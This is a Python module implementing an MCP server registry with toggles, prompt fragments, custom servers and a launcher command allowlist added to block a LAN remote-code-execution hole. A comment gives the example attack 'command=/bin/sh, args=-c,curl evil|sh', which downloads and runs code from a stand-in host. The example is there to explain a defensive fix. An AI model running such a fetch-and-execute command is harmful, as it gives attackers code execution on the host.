"""M29.1 — MCP server registry.

The built-in list of MCP servers is a **starter / example** set (in
`data/mcp_servers_starter.json`). It is used to bootstrap a user config
**if none is found** on first load. After bootstrap the user state file
controls enables, fragments and custom servers. Package can still supply
updated starter definitions (commands, specs) on upgrades.

Server sources:
  - `preloaded` — from the starter example (toggle on/off + edit fragments;
                  the definitions come from starter but user state overrides
                  runtime flags). Cannot remove.
  - `custom`    — added at runtime via `add_custom()`. Removable.

State persisted to a single JSON file. The starter is only a loader seed.
"""

from __future__ import annotations

import json
import logging
import os
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Literal

log = logging.getLogger("mcp_registry")

STARTER_FILE = Path(__file__).resolve().parent.parent / "data" / "mcp_servers_starter.json"
# Back-compat alias for tests and any direct importers
SEED_FILE = STARTER_FILE

DEFAULT_STATE_FILE = (
    Path.home() / "reachy-subconscious-expression-app"
    / "external_profiles" / "subconscious_expression"
    / "mcp_servers_state.json"
)

# M49.7 — command allowlist closes the unauth-RCE CRITICAL flagged by critic 4
# of the wave-9 fan-out. Without this, anyone on the LAN who reaches the
# /mcp_bridges/add_custom or /mcp_bridges/base endpoints could post
# `command=/bin/sh, args=-c,curl evil|sh` and the daemon would spawn it.
# Even with the M49.6 family-tier auth in place, defence-in-depth: the
# accept-set of launcher binaries should be small.
#
# Default set covers every launcher used by the 14 preloaded servers (uvx)
# plus the obvious alternatives a user might legitimately want for a custom
# bridge. Extend via REACHY_MCP_COMMAND_ALLOWLIST (additive, never
# restrictive — to avoid lock-out by misconfig).
MCP_COMMAND_ALLOWLIST: frozenset[str] = frozenset(
    {"uvx", "npx", "python", "python3", "node", "deno"}
)


def effective_command_allowlist() -> frozenset[str]:
    """Return MCP_COMMAND_ALLOWLIST plus any extras from
    REACHY_MCP_COMMAND_ALLOWLIST (comma-separated). Defaults are always
    included — env can only extend, never restrict."""
    extra = os.environ.get("REACHY_MCP_COMMAND_ALLOWLIST", "")
    extras = {e.strip() for e in extra.split(",") if e.strip()}
    return MCP_COMMAND_ALLOWLIST | extras


def _check_command_allowed(command: str, *, path: str) -> None:
    """Raise ValueError if command is not in the effective allowlist.
    `path` is the registry path (e.g. server id) for the audit log."""
    allowed = effective_command_allowlist()
    if command not in allowed:
        log.warning(
            "MCP allowlist rejected: command=%r path=%s", command, path
        )
        raise ValueError(
            f"command {command!r} not in allowlist; allowed: "
            f"{sorted(allowed)}"
        )


SeedSource = Literal["preloaded", "custom"]


@dataclass
class MCPServerConfig:
    id: str
    display_name: str
    description: str
    command: str
    args: list[str] = field(default_factory=list)
    env: dict[str, str] = field(default_factory=dict)
    source: SeedSource = "preloaded"
    enabled: bool = False
    prompt_fragment: str = ""
    default_prompt_fragment: str = ""
    url_hint: str = ""
    # M29.3 — per-tool whitelist/blacklist applied after list_tools() discovery.
    # Shape: {"mode": "whitelist"|"blacklist"|"none", "tools": [...]}
    tool_filter: dict = field(default_factory=lambda: {"mode": "none", "tools": []})

    def to_mcp_dict(self) -> dict:
        """Shape used by Claude Desktop / Cursor / etc. — mcpServers entry."""
        return {"command": self.command, "args": list(self.args), "env": dict(self.env)}


class MCPRegistry:
    """Load preloaded seed + state overlay; provide toggle + prompt-fragment API."""

    def __init__(self, state_path: Path | None = None, starter_path: Path | None = None) -> None:
        self.state_path = state_path or DEFAULT_STATE_FILE
        self.starter_path = starter_path or STARTER_FILE
        # Back-compat
        self.seed_path = self.starter_path
        self._servers: dict[str, MCPServerConfig] = {}
        self._load()

    # ---- I/O ------------------------------------------------------------

    def _load(self) -> None:
        # Bootstrap user state from the *starter example* if none found.
        # This makes the package list "just an example / starter loader config".
        if not self.state_path.exists():
            self._bootstrap_starter_state()

        # 1. Load definitions from starter (example). These provide the
        #    command/args/env templates for "preloaded" entries. The actual
        #    enabled state + overrides live in the (bootstrapped or user) state.
        if self.starter_path.exists():
            starter = json.loads(self.starter_path.read_text())
            for sid, data in (starter.get("servers") or {}).items():
                self._servers[sid] = MCPServerConfig(
                    id=sid,
                    display_name=data.get("display_name") or sid,
                    description=data.get("description") or "",
                    command=data.get("command", "uvx"),
                    args=list(data.get("args") or []),
                    env=dict(data.get("env") or {}),
                    source="preloaded",
                    enabled=False,
                    prompt_fragment="",
                    default_prompt_fragment=data.get("default_prompt_fragment") or data.get("description") or "",
                    url_hint=data.get("url_hint") or "",
                )

        # 2. Overlay state (user toggles + prompt fragments + custom servers)
        if self.state_path.exists():
            try:
                state = json.loads(self.state_path.read_text())
            except Exception:
                log.warning("state file unreadable; ignoring")
                state = {}
            for sid, st in (state.get("servers") or {}).items():
                if sid in self._servers:
                    self._servers[sid].enabled = bool(st.get("enabled", False))
                    self._servers[sid].prompt_fragment = st.get("prompt_fragment", "")
                    if "tool_filter" in st:
                        self._servers[sid].tool_filter = dict(st["tool_filter"])
            for c in (state.get("custom") or []):
                cfg = MCPServerConfig(
                    id=c["id"],
                    display_name=c.get("display_name") or c["id"],
                    description=c.get("description") or "",
                    command=c.get("command", "uvx"),
                    args=list(c.get("args") or []),
                    env=dict(c.get("env") or {}),
                    source="custom",
                    enabled=bool(c.get("enabled", False)),
                    prompt_fragment=c.get("prompt_fragment") or "",
                    default_prompt_fragment=c.get("default_prompt_fragment") or "",
                    url_hint=c.get("url_hint") or "",
                )
                self._servers[cfg.id] = cfg

    def _bootstrap_starter_state(self) -> None:
        """If no user MCP state exists, seed it from the starter example.
        This realizes "use the default list only as a starter loader config
        if none found"."""
        if not self.starter_path.exists():
            return
        try:
            starter = json.loads(self.starter_path.read_text())
            servers_state: dict = {}
            for sid, data in (starter.get("servers") or {}).items():
                # Preserve the conventional default (HA on, others off)
                is_ha = sid == "home_assistant"
                servers_state[sid] = {
                    "enabled": bool(is_ha),
                    "prompt_fragment": "",
                    "tool_filter": {"mode": "none", "tools": []},
                }
            payload = {"version": 1, "servers": servers_state, "custom": []}
            self.state_path.parent.mkdir(parents=True, exist_ok=True)
            _tmp = self.state_path.with_suffix(self.state_path.suffix + ".tmp")
            with open(_tmp, "w", encoding="utf-8") as _f:
                _f.write(json.dumps(payload, indent=2))
                _f.flush()
                os.fsync(_f.fileno())
            _tmp.replace(self.state_path)
            log.info("Bootstrapped starter MCP state to %s (from %s)", self.state_path, self.starter_path)
        except Exception:
            log.exception("Failed to bootstrap MCP starter state")

    def _save(self) -> None:
        servers_state = {
            sid: {
                "enabled": s.enabled,
                "prompt_fragment": s.prompt_fragment,
                "tool_filter": dict(s.tool_filter),
            }
            for sid, s in self._servers.items() if s.source == "preloaded"
        }
        custom = [asdict(s) for s in self._servers.values() if s.source == "custom"]
        payload = {"version": 1, "servers": servers_state, "custom": custom}
        self.state_path.parent.mkdir(parents=True, exist_ok=True)
        _tmp = self.state_path.with_suffix(self.state_path.suffix + ".tmp")
        with open(_tmp, "w", encoding="utf-8") as _f:
            _f.write(json.dumps(payload, indent=2))
            _f.flush()
            os.fsync(_f.fileno())
        _tmp.replace(self.state_path)

    # ---- query ----------------------------------------------------------

    def list_all(self) -> list[MCPServerConfig]:
        return sorted(self._servers.values(), key=lambda s: (s.source, s.id))

    def list_enabled(self) -> list[MCPServerConfig]:
        return [s for s in self._servers.values() if s.enabled]

    def get(self, server_id: str) -> MCPServerConfig | None:
        return self._servers.get(server_id)

    # ---- toggle ---------------------------------------------------------

    def enable(self, server_id: str) -> bool:
        s = self._servers.get(server_id)
        if s is None:
            return False
        s.enabled = True
        self._save()
        log.info("enabled %r", server_id)
        return True

    def disable(self, server_id: str) -> bool:
        s = self._servers.get(server_id)
        if s is None:
            return False
        s.enabled = False
        self._save()
        log.info("disabled %r", server_id)
        return True

    def set_prompt_fragment(self, server_id: str, text: str) -> bool:
        s = self._servers.get(server_id)
        if s is None:
            return False
        s.prompt_fragment = text
        self._save()
        return True

    def set_tool_filter(self, server_id: str, mode: str, tools: list[str]) -> bool:
        """M29.3 — set per-tool whitelist / blacklist. mode in {"whitelist","blacklist","none"}."""
        if mode not in {"whitelist", "blacklist", "none"}:
            return False
        s = self._servers.get(server_id)
        if s is None:
            return False
        s.tool_filter = {"mode": mode, "tools": list(tools)}
        self._save()
        return True

    # ---- effective prompt fragment + aggregation -----------------------

    def effective_prompt_fragment(self, server_id: str) -> str:
        """User override wins; falls back to seed default."""
        s = self._servers.get(server_id)
        if s is None:
            return ""
        return s.prompt_fragment or s.default_prompt_fragment

    def aggregated_prompt_addendum(self) -> str:
        """Concat effective prompt fragments of enabled servers, blank-line-separated.

        Empty fragments are skipped (no extra newlines)."""
        parts: list[str] = []
        for s in self._servers.values():
            if not s.enabled:
                continue
            text = (s.prompt_fragment or s.default_prompt_fragment).strip()
            if text:
                parts.append(text)
        return "\n\n".join(parts)

    # ---- custom server CRUD --------------------------------------------

    def add_custom(self, cfg: MCPServerConfig) -> bool:
        """Add a new user-defined server. Returns False if the id collides
        with a preloaded server. Raises ValueError if cfg.command is not in
        the effective allowlist (M49.7)."""
        existing = self._servers.get(cfg.id)
        if existing is not None and existing.source == "preloaded":
            return False
        # M49.7 — allowlist check before any state mutation.
        _check_command_allowed(cfg.command, path=f"add_custom/{cfg.id}")
        cfg.source = "custom"
        self._servers[cfg.id] = cfg
        self._save()
        log.info("MCP added: server_id=%s command=%s", cfg.id, cfg.command)
        return True

    def remove(self, server_id: str) -> bool:
        """Remove a custom server. Preloaded servers can be disabled but not removed."""
        s = self._servers.get(server_id)
        if s is None:
            return False
        if s.source != "custom":
            return False
        del self._servers[server_id]
        self._save()
        log.info("removed custom %r", server_id)
        return True

    # ---- export ---------------------------------------------------------

    def to_mcp_servers_dict(self) -> dict:
        """Claude Desktop / Cursor mcpServers shape, only enabled servers."""
        return {s.id: s.to_mcp_dict() for s in self._servers.values() if s.enabled}

    # ---- raw-base merge (M29.6) ----------------------------------------

    @property
    def base_config_path(self) -> Path:
        """Adjacent to state_path. Holds a user-supplied {mcpServers: {...}} JSON."""
        return self.state_path.parent / "mcp_servers_base.json"

    def read_base_config(self) -> dict:
        """Return the user-supplied base config (or empty)."""
        p = self.base_config_path
        if not p.exists():
            return {}
        try:
            data = json.loads(p.read_text())
            if isinstance(data, dict):
                return data
        except Exception:
            log.warning("base config unreadable; ignoring")
        return {}

    def write_base_config(self, payload: dict) -> bool:
        """Persist the user-supplied base. Must be a dict with mcpServers key
        OR a bare mcpServers-shaped dict; we normalize. Returns False on
        invalid shape.

        M49.7 — every entry's `command` must be in the effective allowlist.
        ALL-OR-NOTHING: if any entry is rejected, the registry is unchanged
        and ValueError is raised (we won't partially apply a mixed
        safe/unsafe config)."""
        if not isinstance(payload, dict):
            return False
        if "mcpServers" in payload:
            servers = payload.get("mcpServers")
        else:
            servers = payload  # bare {id: {...}} also accepted
        if not isinstance(servers, dict):
            return False
        for sid, cfg in servers.items():
            if not isinstance(cfg, dict):
                return False
            if not cfg.get("command"):
                return False
        # M49.7 — validate every command up front. First-rejection wins;
        # raises ValueError (no partial write).
        for sid, cfg in servers.items():
            _check_command_allowed(cfg["command"], path=f"base/{sid}")
        normalized = {"mcpServers": servers}
        self.base_config_path.parent.mkdir(parents=True, exist_ok=True)
        _tmp = self.base_config_path.with_suffix(self.base_config_path.suffix + ".tmp")
        with open(_tmp, "w", encoding="utf-8") as _f:
            _f.write(json.dumps(normalized, indent=2))
            _f.flush()
            os.fsync(_f.fileno())
        _tmp.replace(self.base_config_path)
        return True

    def clear_base_config(self) -> bool:
        p = self.base_config_path
        if p.exists():
            p.unlink()
            return True
        return False

    def aggregate_with_base(self) -> dict:
        """Compose the FINAL launch dict: user's base ∪ enabled registry servers.

        Precedence: enabled registry servers WIN over base entries with the
        same id. Rationale: if the user toggles a registry entry on in the
        UI, that's their most recent explicit choice."""
        base = (self.read_base_config().get("mcpServers") or {}) if self.read_base_config() else {}
        enabled = self.to_mcp_servers_dict()
        merged = {**base, **enabled}
        return {"mcpServers": merged}
